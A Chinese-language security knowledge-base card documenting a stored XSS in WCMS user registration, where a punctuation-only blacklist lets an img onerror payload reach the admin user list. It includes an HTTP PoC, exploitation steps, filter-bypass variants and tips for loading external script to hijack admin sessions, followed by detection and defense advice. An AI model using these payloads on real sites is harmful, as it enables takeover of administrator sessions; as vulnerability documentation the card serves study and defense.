---
id: web-generic-xss-wcms-register-username-blacklist-punctuation-bypass
title: WCMS 注册用户名存储型 XSS：filter 黑名单只滤 *./?-%! 标点，img onerror 载荷不含黑名单字符直达后台用户列表
type: scenario
domain: web
path: web/generic/xss
technique: wcms-username-register-stored-xss-punctuation-blacklist-bypass
tags:
- xss
- stored-xss
- php
- wcms
- blacklist-bypass
- registration
cve: []
severity: medium
confidence: high
status: verified
created: '2026-12-10'
updated: '2026-12-10'
verification:
  verified_by: V1045
  verified_at: '2026-12-10T14:55:47+08:00'
  notes: 已对照原文与27张图核对；filter正则#[\*\.\/\?\-\%\!]+#i、script因斜杠被拒、img onerror载荷注册成功、memberadmin/getallmember后台弹窗均与图证一致；原文未给WCMS版本，未设affected_versions
url: /docs/web/generic/xss/web-generic-xss-wcms-register-username-blacklist-punctuation-bypass/
draft: false
kb_aliases:
- WCMS 存储型 XSS
- 注册用户名 XSS
- 标点黑名单绕过
- img src onerror 绕过
- memberadmin getallmember XSS
- 用户名中包含了标点符号
---

## 一句话结论

WCMS 前台注册时用户名只经过 `filter()` 的正则黑名单 `#[\*\.\/\?\-\%\!]+#i`（仅过滤 `* . / ? - % !` 七个标点），未做 HTML 实体编码也未过滤尖括号与事件属性；注册 `username=<img src=x onerror=alert(1)>` 即可通过并入库，管理员打开后台用户列表（`memberadmin/getallmember`）时用户名被原样渲染，触发存储型 XSS。

## 原理

- **写入点**：`/index.php?anonymous/setregister` 注册接口接收 `username`、`mobile_phone`、`email`、`password`；`MemberService` 在入库前调用 `filter($userInfo['username'])`，命中则返回“用户名中包含了标点符号”。
- **过滤逻辑**：`filter($str)` 的实现是 `preg_match("#[\*\.\/\?\-\%\!]+#i", $str)`——字符类只包含 `*`、`.`、`/`、`?`、`-`、`%`、`!`。这是针对“句点/斜杠/百分号等”的格式限制，而不是 XSS 过滤：`<`、`>`、`=`、`'`、`(`、`)`、空格、字母均不在黑名单内。
- **为什么 `<script>` 过不去而 `<img>` 能过**：常见 payload `<script>alert('xss')</script>` 的闭合标签含 `/`，命中黑名单被打回（原文实测返回“用户名中包含了标点符号”）；而 `<img src=x onerror=alert(1)>` 不含上述任何字符，直接通过。
- **触发点**：用户名在后台“用户”管理列表（`memberadmin/getallmember`）中显示；模板未做 HTML 编码，浏览器把用户名当 HTML 解析，`src=x` 加载失败即触发 `onerror=alert(1)`。
- **为什么是存储型**：payload 随注册数据持久化到数据库，并非反射；任何查看用户列表的管理员都会触发，可用于打后台 Cookie/会话（后台鉴权依赖 openid Cookie，具体可窃取性与模板/HttpOnly 配置相关）。

## 触发条件

- 目标为 WCMS（原文环境 PHP 5.3.29 + MySQL，前台开放注册）。
- 注册接口对用户名只做上述标点黑名单，未做 HTML 编码或 XSS 过滤。
- 后台用户列表模板将用户名原样输出到 HTML（未编码）。
- 管理员会访问该列表（或其它渲染用户名的后台页面）。

## 利用步骤

1. 打开注册页 `/index.php?anonymous/register`，姓名填不含 `* . / ? - % !` 的 XSS payload，如 `<img src=x onerror=alert(1)>`，其余手机号/邮箱/密码任意。
2. 提交 `POST /index.php?anonymous/setregister`，确认返回 `{"status":true,"message":"注册成功"}`；输入 `username=<script>alert(1)</script>` 会被“用户名中包含了标点符号”拒绝，可对照验证黑名单范围。
3. 等待管理员访问后台“用户”列表（`/index.php?memberadmin/getallmember`），或主动诱导管理员查看新注册用户。
4. 验证弹窗；实战可换成加载外部 JS 的 payload（注意不能含 `/`，可用 `atob`/`fromCharCode` 或外部域名字符串拼接规避），进而读取后台页面内容/发起后台操作。

## PoC

```http
POST /index.php?anonymous/setregister HTTP/1.1
Host: target
Content-Type: application/x-www-form-urlencoded

mobile_phone=19888889999&email=123456%40qq.com&password=123456&username=<img src=x onerror=alert(1)>
```

```text
# 响应：{"status":true,"message":"注册成功","data":null}

# 对比：username=<script>alert('xss')</script>
# 响应：{"status":false,"message":"用户名中包含了标点符号"}
#（闭合标签 </script> 中的 / 命中黑名单 [*.\/?\-%!]）
```

管理员侧访问：

```http
GET /index.php?memberadmin/getallmember HTTP/1.1
Host: target
Cookie: openid=<admin 登录 Cookie>
```

用户列表渲染 `<img src=x onerror=alert(1)>` 时弹窗。原文有截图验证；PoC 未在本机复跑。

## 变体与关联

- 变体：黑名单过滤的是格式类标点，任何不含 `* . / ? - % !` 的 HTML 标签/事件（`<svg onload=...>`、`<details open ontoggle=...>`、`<img src onerror=...>`）都可尝试；带引号属性可改用无引号形式。
- 关联：`web/generic/xss` 下“前端过滤黑名单字符集不完整”“后台管理页存储型 XSS”类卡可对照；本卡特点在于过滤规则本身与安全无关（标点格式限制），却被当作唯一边界。
- 边界：若服务端另有 HTML 编码输出、CSP 或 Cookie HttpOnly，则危害收窄；payload 需避开 `-` 与 `%` 字符（如不用 `javascript:`、不用 URL 编码触发）。

## 检测与防御

- 检测（代码审计）：注册/资料修改等用户可控字段进入后台展示路径时，检查是否存在“只过滤有限标点字符”的 `preg_match` 黑名单而缺少 `htmlspecialchars`/模板自动转义；关注 `memberadmin/getallmember` 等列表模板的输出编码。
- 检测（流量）：注册请求参数中出现 `<`、`>` 与 `onerror`/`onload` 等事件属性；同一账号注册后管理员后台出现异常弹窗/外联请求。
- 防御：输出编码优先（模板转义 `htmlspecialchars($v, ENT_QUOTES, 'UTF-8')`），输入侧使用白名单（用户名字符集限制）且与安全过滤分开；后台关键操作加二次验证；Cookie 设置 HttpOnly/Secure，部署 CSP；对用户生成内容做统一 XSS 审计。
